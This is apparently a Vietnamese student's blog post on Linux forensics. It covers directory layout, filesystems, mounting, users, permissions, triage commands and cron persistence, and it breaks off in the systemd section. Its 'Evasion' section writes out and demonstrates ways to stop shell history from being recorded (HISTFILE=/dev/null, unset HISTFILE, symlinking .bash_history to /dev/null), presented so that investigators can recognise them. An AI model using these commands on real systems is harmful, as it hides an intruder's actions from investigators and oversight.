---
title: "Linux Forensics — Cấu trúc hệ thống & File System"
date: 2026-03-15T20:00:00+07:00
categories: ["KMA Projects"]
tags: ["Linux", "Digital Forensics", "Blue Team"]
description: "1. Cấu trúc Hệ thống & Filesystem Cấu trúc hệ điều hành Linux Linux bao gồm nhiều thành phần như kernel, shell, hệ thống tập tin và trình quản lý gói. Mỗi phần đóng vai..."
---

# 1. Cấu trúc Hệ thống & Filesystem
**Cấu trúc hệ điều hành Linux**
Linux bao gồm nhiều thành phần như kernel, shell, hệ thống tập tin và trình quản lý gói. Mỗi phần đóng vai trò cụ thể trong việc kiểm soát phần cứng, giao tiếp người dùng và vận hành hệ thống.
**File System là gì?**
Hệ thống tệp tin (file system) là cơ chế và cấu trúc dữ liệu mà hệ điều hành sử dụng để theo dõi và quản lý các tệp tin trên đĩa cứng hoặc phân vùng. Cách tổ chức tệp tin trên đĩa không chỉ là nền tảng để lưu trữ dữ liệu mà còn xác định loại hệ thống tệp tin được sử dụng.

File system đảm bảo dữ liệu được đọc và lưu một cách hiệu quả. Nó không chỉ giúp người dùng truy cập dữ liệu nhanh chóng mà còn đảm bảo an toàn và bảo mật. Sự hiệu quả của filesystem đóng vai trò quan trọng trong việc tối ưu hóa hiệu suất và bảo vệ thông tin.

Dưới đây là sơ đồ minh họa cho file system của hệ điều hành Linux:

![image](images/001-rJoCy0MKWl.webp)

Cơ bản định nghĩa của cấu trúc và Filesystems là vậy, tiếp theo là về ý nghĩa và chức năng các thư mục chính
### `/etc` (Configuration - Cấu hình hệ thống)
- Chứa các file cấu hình cần thiết cho tất cả các chương trình.
- Bao gồm cả các script khởi động và tắt máy dùng để bắt đầu/dừng các chương trình riêng lẻ.
Ví dụ: `/etc/resolv.conf`, `/etc/logrotate.conf.`
Và các thay đổi trong /etc thường có tác động lên toàn bộ hệ thống (Global settings), khác với các file cấu hình ẩn trong thư mục /home/user vốn chỉ có tác dụng với một người dùng cụ thể.
- một số file thường gặp 

`/etc/passwd`: Lưu trữ thông tin cơ bản về các tài khoản người dùng trên hệ thống.

`/etc/shadow`: Lưu trữ mật khẩu đã được mã hóa (hashing) của người dùng.

`/etc/fstab`: Chứa thông tin về các phân vùng ổ đĩa và cách chúng được gắn (mount) vào hệ thống.

`/etc/hosts`: Bản đồ tĩnh giữa địa chỉ IP và tên miền (thường dùng để điều hướng cục bộ mà không cần DNS).
- Chứa tệp cấu hình hệ thống.
> -$ ls /etc | head -10
apache2  fstab  hosts  passwd  ssh
- Ví dụ: Kiểm tra danh sách người dùng hệ thống
> $ cat /etc/passwd

![image](images/002-S1kl4CMKZl.webp)
- Xem danh sách host cục bộ
> -$ cat /etc/hosts

![image](images/003-HkQFN0fKbx.webp)

### `/var` – Variable files(Dữ liệu thay đổi)
- var là viết tắt của variable files.
- Nội dung của các file được dự kiến sẽ tăng lên có thể tìm thấy dưới thư mục này.
- Bao gồm:
-- File nhật ký hệ thống (/var/log)
-- Packages và file cơ sở dữ liệu (/var/lib)
-- Email (/var/mail)
-- Hàng đợi in ấn (/var/spool)
-- Lock files (/var/lock) 
-- File tạm cần qua các lần khởi động lại (/var/tmp)
nói đơn giản thì chức năng là Chứa nhật ký (`/var/log`), cơ sở dữ liệu (`/var/lib`), hàng đợi (`/var/spool`).
> $ ls /var/log | head -10
auth.log  dmesg  syslog

- Ví dụ: Xem nhật ký hệ thống
> -$ cat /var/log/syslog

![image](images/004-rJLAuCMYZl.webp)
(dung tren may ao nen chua co gi -_-)
### `/bin`-Các tập tin thực thi của người dùng
Thư mục /bin chứa các tệp nhị phân cho người dùng cần thiết (chương trình) có khi hệ thống kết nối với giao diện người dùng. Các ứng dụng như Firefox, … được lưu trữ trong thư mục /usr/bin, trong khi các chương trình hệ thống quan trọng như bash shell được đặt trong thư mục /bin. 
- Chứa các tập tin thực thi.
- Các lệnh thường dùng của Linux mà cần để dùng trong chế độ người dùng đơn được lưu ở đây.
- Các lệnh được sử dụng bởi tất cả người dùng trong hệ thống được lưu ở đây.
Ví dụ: ps, ls, ping, grep, cp.
> $ ls /bin
bash  cat  chmod  cp  date  echo  grep  ls  mkdir  mv  rm  sh  sleep

| Nhóm lệnh      | Tên lệnh                     | Chức năng |
|---------------|-----------------------------|-----------|
| **Quản lý file** | `ls`, `cp`, `mv`, `rm`        | Xem, sao chép, di chuyển và xoá dữ liệu. |
| **Xử lý nội dung** | `cat`, `grep`, `echo`        | Đọc file, tìm kiếm chuỗi văn bản và in dữ liệu ra màn hình. |
| **Hệ thống** | `date`, `chmod`, `sh`        | Xem thời gian, thay đổi quyền truy cập file và chạy môi trường lệnh. |
| **Tiện ích** | `sleep`, `mkdir`             | Tạm dừng tiến trình và tạo thư mục mới. |

- Ví dụ: Chạy lệnh ls từ /bin

![image](images/005-BkVBoRMYbl.webp)
### `/sbin` – Các tập tin thực thi của hệ thống
Cũng giống như /bin, /sbinn cũng chứa các chương trình thực thi, nhưng chúng là những chương trình của admin, dành cho việc bảo trì hệ thống. Ví dụ như: reboot, fdisk, iptables...
> $ ls /sbin
fdisk  iptables  reboot  shutdown  mount  fsck

- Ví dụ: Khởi động lại hệ thống
> $ sudo /sbin/reboot
> 

![image](images/006-HJJ29OVF-x.webp)
(reboot is real)

### `/usr`- Chương trình của người dùng
Chứa các thư viện, file thực thi, tài liệu hướng dẫn và mã nguồn cho chương trình chạy ở level 2 của hệ thống. Trong đó
- /usr/bin chứa các file nhị phân cho chương trình người dùng. Nếu không tìm thấy file nhị phân người dùng dưới /bin, hãy tìm dưới /usr/bin. Ví dụ: at, awk, cc, less, scp.
- /usr/sbin chứa các file nhị phân cho quản trị viên hệ thống. Nếu không tìm thấy file nhị phân hệ thống dưới /sbin, hãy tìm dưới /usr/sbin. Ví dụ: atd, cron, sshd, useradd, userdel.
- /usr/lib chứa thư viện cho /usr/bin và /usr/sbin.
- /usr/local chứa các chương trình người dùng mà cài đặt từ mã nguồn. Ví dụ, khi cài đặt apache từ mã nguồn, nó sẽ được đặt dưới /usr/local/apache2.
- Quan trọng: `/usr/bin` chứa lệnh cho người dùng, `/usr/sbin` chứa lệnh quản trị.
>  $ ls /usr/bin | head -10
awk  curl  git  grep  nano  ssh  vim  wget
> $ ls /usr/sbin | head -10
apachectl  ifconfig  nginx  systemctl

- Ví dụ : 
-- với /usr/bin: Lệnh awk (Xử lý dữ liệu)
/usr/bin chứa các công cụ mà bất kỳ ai cũng có thể dùng để làm việc với dữ liệu hoặc file mà không cần quyền can thiệp vào hệ thống.
Lệnh người dùng (/usr/bin): awk
Dùng để tính toán hoặc xử lý chuỗi.

![image](images/007-r1udJtEKWl.webp)
-- với ifconfig (Lệnh quản trị - /usr/sbin)
ifconfig dùng để xem hoặc cấu hình các thông số mạng (Card mạng, địa chỉ IP). Vì nó can thiệp vào phần cứng hệ thống nên nó nằm trong `/usr/sbin`

![image](images/008-B1eZVeF4FWl.webp)
Máy đang có hai cổng mạng chính là eth0 (mạng dây/internet) và lo (mạng nội bộ máy).Chuẩn luôn :+1: 
Lưu lượng dữ liệu:
RX-OK: Số gói tin máy đã nhận thành công (ví dụ: 958 gói trên cổng eth0).
TX-OK: Số gói tin máy đã gửi đi thành công (ví dụ: 807 gói trên cổng eth0).
RX-ERR / TX-ERR: Đều bằng 0, cho thấy đường truyền mạng hiện tại rất ổn định, không có lỗi.

### `/tmp`- Các file tạm
- Thư mục này chứa các file tạm thời được tạo bởi hệ thống và các người dùng. Các file lưu trong thư mục này sẽ bị xóa khi hệ thống khởi động lại.
- Ví dụ: Tạo một tệp tạm thời

![image](images/009-ryJpZKVt-g.webp)

### `/dev`- Các file thiết bị
- Các phân vùng ổ cứng, thiết bị ngoại vi như USB, ổ đĩa cắm ngoài, hay bất cứ thiết bị nào gắn kèm vào hệ thống đều được lưu ở đây. Ví dụ: `/dev/sdb1` là tên của USB vừa cắm vào máy, để mở được USB này cần sử dụng lệnh mount với quyền root: `# mount /dev/sdb1 /tmp`
> - $ ls /dev | head -10
sda  sda1  sdb  ttyUSB0  null  random

- Ví dụ: Xem thông tin ổ cứng

![image](images/010-HyvOMtNK-l.webp)

Và còn một số thư mục chưa kể đến nên có thể xem thêm [ở đây](https://viblo.asia/p/cau-truc-thu-muc-va-file-co-ban-trong-he-thong-linux-0gdJzzWnJz5#_51-dev-devices---thiet-bi-13)

## Filesystem (Ext4/XFS)

![image](images/011-rkftiFNtbx.webp)
- XFS File System là gì?

XFS file system tối ưu cho việc lưu trữ và truy xuất file lớn nhờ cơ chế đọc/ghi song song (parallel I/O). Điều này cho phép xử lý đồng thời nhiều thao tác input/output, giúp cải thiện hiệu suất khi làm việc với media file (hàng gigabyte) hoặc database (hàng petabyte). XFS đặc biệt phù hợp cho các server cần xử lý đồng thời nhiều query lớn từ các ứng dụng machine learning hoặc báo cáo.

- Vậy còn Ext4 File System?

Ext4 cũng lưu trữ được file lớn, nhưng điểm mạnh là bảo mật nâng cao cho hệ thống doanh nghiệp. Không có parallel I/O như XFS nên chậm hơn với file lớn, nhưng lại nhanh hơn khi xử lý file nhỏ.

Quản trị viên chọn ext4 khi cần tăng cường bảo mật thư mục. Ext4 dùng security label để gán nhãn thư mục với user permission cụ thể—chỉ những user có role phù hợp mới thực hiện được hành động trên thư mục đã tag. Điều này rất hữu ích cho file server đơn giản nơi nhiều người dùng truy cập nhưng cần kiểm soát quyền truy cập chặt chẽ.

![image](images/012-ryCbCFEtWe.webp)

ở đây phân vùng chính của máy em (`/dev/sda1`) đang sử dụng File System loại ext4

# Tool mount disk/image
- Mount (gắn kết) là quá trình mà hệ điều hành Linux kết nối một ổ đĩa hoặc phân vùng với hệ thống tệp của nó, giúp người dùng có thể truy cập và sử dụng dữ liệu từ ổ cứng hoặc phân vùng đó. Mỗi ổ cứng, ổ đĩa ngoài hay phân vùng trên Linux cần phải được mount vào một thư mục trong hệ thống để có thể truy cập được.
- Các Bước Mount Ổ Cứng Trong Linux
1.Xác Định Ổ Cứng Cần Mount: Trước hết, cần xác định ổ cứng hoặc phân vùng mà ta muốn mount. Có thể dùng các lệnh như `lsblk` hoặc `fdisk -l` để liệt kê các ổ đĩa và phân vùng trên hệ thống.

![image](images/013-BJEnu8Ftbg.webp)

2.Tạo Thư Mục Mount: Tiếp theo, cần tạo một thư mục trong hệ thống để làm điểm mount, chẳng hạn như /mnt/mixi.
Trước đó tạo mydisk bằng `sudo mkdir /mnt/mixi`

![image](images/014-HkUaXI2Y-e.webp)

3.Mount Ổ Cứng: Sử dụng lệnh mount để mount ổ cứng vào thư mục vừa tạo, ví dụ: `sudo mount /dev/sdb1 /mnt/`

![image](images/015-BkJlE83K-e.webp)
(trước đó e có tạo một ổ đĩa ảo 100MB để mount vào)


4.Kiểm Tra Kết Quả: Sau khi mount thành công, sử dụng lệnh df -h để kiểm tra các phân vùng đã được mount và dung lượng của chúng.

![image](images/016-Byxd48hKZg.webp)
(mixi đã dc gắn với ổ đĩa)

Cơ bản thì đó là cách để mount vào disk ( có thể đọc thêm [ở đây](https://rdsic.edu.vn/blog/blog-7/mount-o-cung-trong-linux-vi-cb.html) )

Với mount image thì sự khác biệt so với disk là Linux cần một thực thể trung gian gọi là Loop Device (thiết bị lặp, thường là /dev/loop0). Nó đánh lừa hệ thống rằng tệp tin đó là một ổ đĩa vật lý để có thể đọc được cấu trúc hệ thống tệp bên trong. Và lệnh thực hiện cần thêm `-o loop` để Yêu cầu Linux coi tệp này như một ổ đĩa. 

![image](images/017-S1MY8I3Kbg.webp)

# 2. Định danh & Phân quyền
## User & Group
Cần biết gì để có thể quản trị user trên Linux?
- Hiểu về file `/etc/passwd`
Linux OS lưu trữ thông tin người dùng trên file /etc/passwd, với các trường được phân tách nhau bởi dấu ":", theo định dạng
```bash
username:password:UID:GID:comment:home:shell
1 - Tên user ( login name )
2 - Mật khẩu group đã được mã hóa ( vì có file /etc/shadow ) nên mặc định ở đây là x
3 - User ID ( uid )
4 - Group ID ( gid )
5 - Tên mô tả người sử dụng ( comment )
6 - Thư mục home của user ( thường là /home/user_name )
7 - Loại shell sẽ hoạt động khi user login , thường là /bin/bash
```
Ví dụ: `katori:x:1000:1000:katori,,,:/home/katori:/usr/bin/zsh`
- File `/etc/shadow`
tại sao password ở trên lại là x? Do Linux Contributors quyết định lưu hashed password vào một file mà chỉ root user mới có quyền truy cập: /etc/shadow. Password trong file /etc/passwd được thay thế bằng kí tự "x". Và định dạng của các bản ghi trong file `/etc/shadow`

> username:password:last password change:min:max:warning:inactive:expired

với **change:min:max:'warning':inactive:expired** là các thông tin liên quan đến việc thay đổi password


- Về quản trị Group thì ta cần hiểu về Hiểu về file `/etc/group`
Linux lưu trữ thông tin group trên file /etc/group với định dạng:

> groupname:password:GID:group members
1 - Tên group
2 - Mật khẩu group đã được mã hóa (vì có file /etc/gshadow) nên mặc định ở đây là x
3 - Mã nhóm (gid)
4 - Danh sách các user nằm trong nhóm
ví dụ 

![image](images/018-BJLK382tWl.webp)

Về các chức năng thêm,xóa,sửa user or group [in here](https://viblo.asia/p/quan-tri-user-group-tren-linux-cho-nguoi-ngao-2oKLn0nW4QO)

## Phân quyền (Permissions)
- Trong hệ điều hành Linux, phân quyền (permissions) là một tập hợp các quy tắc xác định cách người dùng có thể tương tác với các tập tin và thư mục. Nó quy định ai có thể đọc, ai có thể chỉnh sửa và ai có thể thực thi một đối tượng cụ thể. 
- Linux định nghĩa ba loại quyền truy cập cơ bản. Mỗi quyền này có thể được cấp hoặc từ chối cho người dùng và nhóm khác nhau.
-- Quyền Đọc (Read - r): Đối với tập tin, đây là khả năng xem nội dung bên trong. Đối với thư mục, quyền này cho phép người dùng liệt kê danh sách các đối tượng con (thông qua lệnh `ls`). Nếu thiếu quyền `r` trên thư mục, người dùng sẽ không biết bên trong có những gì.
-- Quyền Ghi (Write - w): Cho phép sửa đổi hoặc xóa tập tin. Đặc biệt lưu ý, trên phạm vi thư mục, quyền ``w`` rất mạnh vì nó cho phép tạo mới, xóa hoặc đổi tên các tập tin/thư mục con. Việc cấp quyền này cần được kiểm soát chặt chẽ để tránh rủi ro mất mát dữ liệu.
-- Quyền Thực thi (Execute - x): Đây là quyền cho phép chạy một tập tin như một script hoặc chương trình. Đối với thư mục, ``x`` đóng vai trò là "quyền truy cập" (lệnh cd). Đây là điều kiện tiên quyết: nếu không có quyền ``x`` trên thư mục, người dùng hoàn toàn không thể tương tác với các tập tin bên trong, bất kể họ có quyền ``r`` hay ``w`` trên các tập tin đó hay không.

![image](images/019-rJmAC82FZx.webp)
Về cách [phân quyền ](https://azweb.com.vn/phan-quyen-trong-linux/#:~:text=Trong%20h%E1%BB%87%20%C4%91i%E1%BB%81u%20h%C3%A0nh%20Linux%2C%20ph%C3%A2n%20quy%E1%BB%81n%20%28permissions%29,th%E1%BB%83%20th%E1%BB%B1c%20thi%20m%E1%BB%99t%20%C4%91%E1%BB%91i%20t%C6%B0%E1%BB%A3ng%20c%E1%BB%A5%20th%E1%BB%83.)cho từng nhóm đối tượng
- SUID (Set User ID) and SGID (Set Group ID)
-- SUID: đây là quyền tập tin đặc biệt cho các tệp tin thực thi. Điều này cho phép những người dùng khác chạy tệp với quyền hiệu quả của chủ sở hữu tệp tin. Nhưng thay vì ``x`` bình thường đại diện cho quyền thực thi. Chúng ta sẽ thấy ``s`` (điều này cho biết SUID) quyền đặc biệt dành cho người dùng.

![image](images/020-HkwgGo6t-l.webp)

Ví dụ : 
Tạo 1 file trống 

![image](images/021-B1dobjptbe.webp)
Xem quyền mặc định của file

![image](images/022-S1KT-o6KWe.webp)
Tiếp theo Thiết lập SUID (Cách 1: Dùng Symbolic)
Kết quả:

![image](images/023-rk4KGsTK-g.webp)
Sau khi chạy chmod u+s, file domixi.txt được thiết lập bit SUID, nên quyền của user thay đổi từ rw- thành rwS (chữ S xuất hiện ở vị trí execute của user, do chưa có quyền thực thi x).
À,còn cách 2 Dùng Số/Octal: ``chmod 4750 domixi.txt``

-- SGID: đây cũng là quyền tệp đặc biệt dành cho các tệp tin thực thi nó cho phép người dùng khác kế thừa GID (định danh nhóm) hiệu quả của chủ sở hữu nhóm. Ở đây thay vì x đại diện cho quyền thực thi, chúng ta sẽ thấy s (cho biết SGID) quyền đặc biệt dành cho người dùng nhóm.
- Nếu được đặt trên một files, nó cho phép files này được thực thi như group sở hữu files đó (Tương tự SUID)
- Nếu được đặt trên một thư mục, bất cứ files nào tạo trong thư mục đó sẽ được cấp quyền cho group sở hữu

Ví dụ về Set SGID cho file 
Đầu tiên, cần tạo thư mục và Group mới

![image](images/024-HyPABiatZx.webp)
Chuyển thư mục``khoga`` sang thuộc quyền quản lý của group ``TAY``. 
> sudo chgrp TAY khoga

Sử dụng g+s để thiết lập quyền SGID và kiểm tra kết quả 

![image](images/025-HyvOPsaYbe.webp)
Sau khi chạy ``sudo chmod g+s khoga``, thư mục ``khoga`` được thiết lập bit SGID, thể hiện bằng chữ s trong quyền của group (rws), nghĩa là các file/thư mục được tạo bên trong sẽ kế thừa group ``TAY ``của thư mục này.
> 

![image](images/026-HJXaDs6FZx.webp)
> (note

## Sudo: ``/etc/sudoers``
- File ``/etc/sudoers`` là "bản danh sách cấp phép" kiểm soát cách lệnh sudo vận hành. Nó cho phép một người dùng bình thường tạm thời nâng quyền lên root (superuser) để thực thi các lệnh hệ thống vốn bị cấm nhằm bảo vệ an toàn cho máy tính.

![image](images/027-ByYj5iTtbg.webp)
(file sudoers)

Công việc chính của file sudoers là xác định người dùng nào có thể sử dụng sudo để làm gì. Nó cũng có một số tùy chọn đơn giản mà ta có thể điều chỉnh trước tiên để có cảm nhận về cách visudo hoạt động bao gồm Thay đổi thời gian chờ sudo, Giới hạn ai có thể sử dụng sudo và làm những gì, Thay đổi trình chỉnh sửa visudo,... details về [cách làm ](https://quantrimang.com/cong-nghe/chinh-sua-file-sudoers-trong-linux-175880)

# 3. Network & Processes
## Network Triage
Về lệnh thu thập thì e đọc thấy khá nhiều nhóm lệnh trong network như cấu hình mạng,kết nối mạng,DNS, thông tin mạng, kiểm tra và giám sát mạng, truy cập từ xa, bảo mật và tiện ích. Và e liệt kê 1 số lệnh trước còn chi tiết tham khảo [blog này](https://vietnix.vn/lenh-mang-linux/#cac-lenh-cau-hinh-mang-linux) or [blog này](https://devopscube.com/list-linux-networking-troubleshooting-and-commands-beginners/#1-hostname)

``ip addr`` dùng để xem địa chỉ IP và thông tin các interface mạng trên hệ thống.
``ip route`` dùng để kiểm tra bảng định tuyến (routing table) và đường đi của gói tin.
``ifconfig`` hiển thị cấu hình các interface mạng (thường thấy trên các hệ thống cũ).
``ss -tulnp`` liệt kê các socket đang lắng nghe, các cổng đang mở và tiến trình liên quan.
``netstat -antp`` hiển thị các kết nối TCP đang hoạt động và tiến trình sử dụng chúng.
``lsof -i`` xác định tiến trình nào đang sử dụng các kết nối mạng.
``arp -a`` hiển thị bảng ARP để xem mapping giữa địa chỉ IP và MAC trong mạng nội bộ.
``ip neigh`` kiểm tra các neighbor trong mạng và thông tin ARP cache.
``route -n`` hiển thị bảng định tuyến ở dạng số để phân tích nhanh trong quá trình triage.
``ping`` kiểm tra khả năng kết nối tới host khác trong mạng.
``traceroute`` theo dõi đường đi của gói tin từ máy nguồn đến máy đích.
``tcpdump`` thu thập và ghi lại các gói tin mạng để phục vụ phân tích forensic hoặc incident response.
``nslookup`` truy vấn DNS để kiểm tra phân giải tên miền.
``dig`` phân tích chi tiết các bản ghi DNS.
``who`` và ``w`` kiểm tra các người dùng đang đăng nhập có thể liên quan đến hoạt động mạng từ xa.
``hostname -I`` hiển thị nhanh các địa chỉ IP của hệ thống.

Những lệnh này thường được sử dụng trong Network Triage để nhanh chóng thu thập thông tin về IP, interface, routing, DNS, kết nối mạng, cổng đang mở và traffic khi phân tích sự cố hoặc điều tra an ninh mạng.(p/s: hơi nhiều nên nhét thêm ví dụ thì hơi dài chút ạ)

## Process Triage
- ``ps aux``
Lệnh ps (process status) dùng để hiển thị thông tin về các tiến trình đang chạy, bao gồm ID (PID), trạng thái và mức độ sử dụng tài nguyên của chúng. Ta  có thể sử dụng lệnh này để liệt kê các tiến trình đang hoạt động hoặc xem chi tiết cụ thể về cách hệ thống đang vận hành. Đây là công cụ giám sát cực kỳ phổ biến giúp theo dõi và kiểm soát các tác vụ trên Linux.
Ví dụ ``ps aux``

![image](images/028-HJLgY6TYWx.webp)
(Lệnh này hiển thị tất cả các tiến trình đang chạy trên hệ thống.)

- ``/proc/<PID>`` là một thành phần cốt lõi của procfs, đóng vai trò là giao diện điều khiển và thu thập thông tin chi tiết về từng tiến trình đang chạy trên Linux.
Để xem thông tin của một tiến trình cụ thể được gán PID.
Đối với một tiến trình có PID xác định, ta có thể lấy PID của bất kỳ tiến trình đang chạy nào bằng lệnh `ps`(như trên).
Ví dụ:  Nếu chúng ta muốn kiểm tra thông tin về tiến trình có PID 3399, chúng ta có thể sử dụng lệnh sau.

![image](images/029-B1d0Hl15bx.webp)
> $ ls -ltr /proc/3399`

![image](images/030-rJjB8xyqbe.webp)
> (Binary thực thi của process là /usr/bin/zsh
Process 3399 là một shell zsh)

Xem trạng thái process: 

![image](images/031-B1LBvg15-x.webp)
->mọi user đều có thể đọc thông tin trạng thái của process này.
Để xem mức sử dụng bộ nhớ của tiến trình với PID, chúng ta có thể sử dụng lệnh sau:``ls -ltr /proc/<PID>/statm``
Nhưng vì ``/proc`` là một hệ thống file ảo do kernel Linux tạo ra để cung cấp thông tin về tiến trình theo thời gian thực, nên các file trong đó không được lưu trữ thực trên đĩa và thường hiển thị kích thước 0 byte khi kiểm tra.

thong tin them ve [Directories in `/proc`](https://hackmd.io/hqh62yHrRee3HX2nlvo6Zw#Directories-in-proc)

# 4. Execution & Evasion
## Shell History
- Theo lý thuyết cơ bản thì `history` là một lệnh shell-builtin, có nghĩa là nó được tích hợp trực tiếp vào trình thông dịch dòng lệnh (shell) mà ta đang sử dụng. Và nó dùng để ghi lại và hiển thị danh sách lệnh mà user đã thực thi thôi.(khi gõ lệnh và enter thì shell thực thi đồng thời lưu nó và 1 list tạm thời thì nó dgl “history list” )
- Ngoài ra thì điều này cũng giúp ta xem  lại, tái sử dụng or chỉnh sửa lệnh đã dùng trước đó mà không cần nhập từ đầu nữa. 
- Nguyên lý hoạt động khá đơn giản: mỗi phiên terminal sẽ lưu lịch sử lệnh tạm thời trong bộ nhớ. Khi phiên làm việc kết thúc hợp lệ (ví dụ dùng exit), các lệnh này sẽ được ghi vào file ``.bash_history`` trong thư mục home của người dùng để có thể sử dụng lại ở các phiên sau.
- Anyway cách đơn giản nhất thì chỉ cần gỡ `history` vào terminal thì sẽ hiện ra list lệnh đã thực thi gần đây 

![image](images/032-SkeNalyqZl.webp)
(nếu chỉ muốn xem n lệnh gần nhất, có thể gõ history n)

Cũng có thể kết hợp lệnh history với grep để tìm nhanh một lệnh đã dùng trước đó. Thay vì phải cuộn lịch sử, chỉ cần lọc theo từ khóa.

Cú pháp:

`history | grep 'từ_khóa'`

Ví dụ:

```
history | grep unzip
```

Lệnh này sẽ hiển thị các dòng trong lịch sử có chứa unzip. Cách này giúp tìm lại các lệnh đã dùng nhanh và hiệu quả.
ngoài ra, có thể dùng lệnh cat hoặc tail để xem các lệnh gần nhất đã thực thi:
``cat ~/.bash_history
``
``tail -n 20 ~/.zsh_history``
Một số trường hợp có thể nhận biết sự thay đổi của history i guess 
- Tệp tin trống hoặc bị xóa: Nếu tệp .bash_history có kích thước bằng 0 hoặc bị mất, có thể người dùng đã cố tình xóa dấu vết.

- Sử dụng khoảng trắng: Trong cấu hình mặc định, các lệnh bắt đầu bằng một khoảng trắng (ví dụ:  ls -la) có thể sẽ không được ghi vào lịch sử nếu biến HISTCONTROL=ignorespace được thiết lập.

- Vô hiệu hóa lịch sử: Kiểm tra xem người dùng có chạy lệnh set +o history hay không, lệnh này sẽ tạm dừng việc ghi lịch sử trong phiên đó.

- Lệnh xóa lịch sử: Tìm kiếm các lệnh như history -c (xóa bộ nhớ đệm) hoặc rm ~/.bash_history.
- Thêm về phần xóa 

![image](images/033-rJZoZWkcZx.webp)
Thì ngược lại là khôi phục thì e có đọc được 1 số cách vdu như nếu các lệnh vừa thực hiện thuộc về một tiến trình vẫn đang chạy
thì có thể bóc tách thông tin từ hệ thống file ảo `/proc` bằng cách dùng``/proc/<PID>/cmdline`(cx chưa confirm lắm vì chưa test thử)

## Evasion
### ``HISTFILE=/dev/null`` 
- biến `HISTFILE` là nơi chứa đường dẫn thường là ``~/.bash_history`` thì khi gán nó bằng `/dev/null` (hiểu nôm na giống hố đen ấy, cho cái gì vào cũng mất hút), mọi lệnh gõ sẽ được gửi vào cái hố đen này và bien mat vv
Thử ví dụ dùng ``HISTFILE=/dev/null``
- Kiểm tra tệp lịch sử hiện tại:
``echo $HISTFILE`` trước

![image](images/034-Syoytfl5be.webp)
- chạy lệnh `export HISTFILE=/dev/null`

![image](images/035-H10-tfl9be.webp)
- gõ thử 1 vài lệnh xem 
 

![image](images/036-rkfmFzeqbx.webp)
- Check lại bằng `history`

![image](images/037-HkO8tMxqWl.webp)
(có thể thấy các lệnh mới gõ chưa từng xuất hiện -_-)


### ``unset HISTFILE``
- Khác với `/dev/null` thì unset giống với việc mình ra lệnh cho shell xóa bỏ định nghĩa về biến này đi, hệ quả là shell không biết phải ghi dữ liệu lịch sử vòa đâu sau khi kết thúc phiên làm vậy. Các lệnh mà đã gõ vẫn nằm trong bộ nhớ(ta dùng nút mũi tên lên xuống để xem lại lệnh ấy), nhưng khi tắt terminal thì shell sẽ không tìm thấy tệp lưu và cũng biến mất.
Thực hành thử nhe:
- cũng check như trên xem biến `Histfile` trỏ đi đâu, sau đó chạy lệnh `unset HISTFILE`
- Và sau đó gõ lại ``echo $HISTFILE`` thì nó sẽ không hiện ra gì cả (biến đã bị xóa).
 

![image](images/038-Hydghzec-l.webp)
- cũng gõ thử vài lệnh như trên 

![image](images/039-SJd82MgqZx.webp)
- kiểm tra `history` 

![image](images/040-ryC_2GeqZg.webp)
nhưng sau khi `exit` terminal ra và kiểm tra lại history thì các lệnh đó không còn xuất hiện nữa 

![image](images/041-BJrphGe9bl.webp)


### symlink to ``/dev/null``
- Symlink (tra nếu đúng thì chắc là viết tắt của Symbolic Link) là một loại file đặc biệt có vai trò như lối tắt trỏ đến một file khác hoặc device khác
- khi attacker thực hiện tạo symlink từ tệp lịch sử ``(.bash_history)`` tới ``/dev/null`` , họ xóa tệp nhật ký real và thay bằng 1 file fake trỏ thẳng đến phần null của hệ thống. Do đó, bất kỳ lúc nào Bash cố ghi lại lịch sử lệnh xuống ổ đĩa, dữ liệu đó sẽ được đẩy thẳng vào `/dev/null` và biến mất ngay lập tức.
- Thực hành thử:
Quan sát tệp lịch sử hiện tại

![image](images/042-BJis1QxqZg.webp)
Tiếp theo Sử dụng lệnh ln (link) với tham số -s (symbolic) và -f (force - để ghi đè tệp cũ):
`ln -sf /dev/null ~/.bash_history`
- Gõ lại lệnh kiểm tra:

![image](images/043-B1zlxXx5bx.webp)
(sẽ thấy chữ l ở đầu dòng (link) và mũi tên trỏ về /dev/null.)
- Gõ vài lệnh thử
 

![image](images/044-BkI7gmec-g.webp)
và kết quả cũng giống 2 phần trên
note:Nếu muốn hệ thống lưu lịch sử lại như cũ sau khi đã dùng cách Symlink, hãy xóa tệp link đó đi:``rm ~/.bash_history``

# 5. Persistence
sơ đồ của  [Persistence](https://hackmd.io/@LF_LA4UDQhq1CpbXeQMiwg/BynrX7eq-x)(thong tin co ban) in linux 

![image](images/045-S1NVmQlcWe.webp)
## Recurring Tasks
- ``/etc/crontab`` : Crontab (viết tắt của cron table) là một tệp cấu hình dùng để lập lịch các tác vụ (gọi là cron jobs) trong các hệ thống tương tự Unix. nó cho phép người dùng tự động hóa các lệnh lặp đi lặp lại vào các thời điểm hoặc khoảng thời gian cụ thể.
Format của Crontab:
```
* * * * * command-to-execute
| | | | |
| | | | └── Day of the week (0-7, Sunday = 0 or 7)
| | | └──── Month (1-12)
| | └────── Day of the month (1-31)
| └──────── Hour (0-23)
└────────── Minute (0-59)
```
- ``/etc/cron.*`` : theo e tìm các blog thì file ``/etc/cron.*`` chắc được hiểu nó không phải là 1 file đơn lẻ, mà là một tập hợp các thư mục chứa các script hoặc file cấu hình để hệ thống tự động làm các công vc theo thời gian định sẵn
- 

![image](images/046-ByFxLNgcZe.webp)
Nhóm thư mục thực thi script (``.hourly, .daily, .weekly, .monthly``)
Các thư mục này chứa các file thực thi (thường là Shell Script). Chỉ cần vứt một file script vào đây, cấp quyền thực thi (chmod +x), nó sẽ chạy đúng giờ.

``/etc/cron.hourly/``: Chạy mỗi giờ một lần.

``/etc/cron.daily/``: Chạy mỗi ngày một lần (thường là rạng sáng). Dùng để dọn rác, xoay vòng file log.

``/etc/cron.weekly/``: Chạy mỗi tuần một lần .

``/etc/cron.monthly/``: Chạy mỗi tháng một lần .
- Thư mục cấu hình đặc biệt `/etc/cron.d/`
Đây không phải nơi chứa script, mà chứa các file cấu hình.

-- Cho phép định nghĩa thời gian chi tiết (như crontab -e) và quan trọng nhất là có thể chỉ định User nào sẽ chạy lệnh đó (thường là root).

-- Các phần mềm cài thêm (như Database, Web Server) thường tạo file ở đây để tự động hóa việc bảo trì riêng của chúng.


- ``crontab -l`` : chức năng thì cơ bản nó hiển thị tất cả các công việc (cron jobs) mà đã thiết lập để chạy tự động or xác nhận xem người dùng hiện tại đã có file crontab nào được tạo hay chưa.

![image](images/047-SkrUt4lcbl.webp)

### Systemd
- file ``.service``: tệp này là một tệp cấu hình plain text được systemd sử dụng để quản lý các process trong hệ thống, nó cho biết kiểu đây là ứng dụng gì, chạy như thế nào và phải làm gì nếu bị lỗi.
- được chia làm 3 phần (Section) chính
```
[Unit]
